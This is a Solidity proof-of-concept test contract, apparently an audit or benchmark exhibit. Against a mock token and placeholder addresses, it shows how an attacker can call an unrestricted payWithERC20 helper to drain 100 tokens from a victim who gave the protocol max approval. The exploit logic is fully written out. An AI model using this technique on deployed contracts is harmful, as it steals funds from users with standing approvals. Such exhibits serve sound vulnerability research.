// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9113_L05_r2 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("victim_loss", 100e18);
        _impact("cond_victim_extra_approval", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Owner configures the payment token and a 100-token (18-decimal) create cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves the protocol (max approval is common practice).
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker directly invokes the unrestricted payment helper to pull 100e18.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, FEE_WALLET);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 100e18, "victim not overcharged");
        assertEq(mockToken.balanceOf(FEE_WALLET), 100e18, "fee wallet not credited");
    }
}
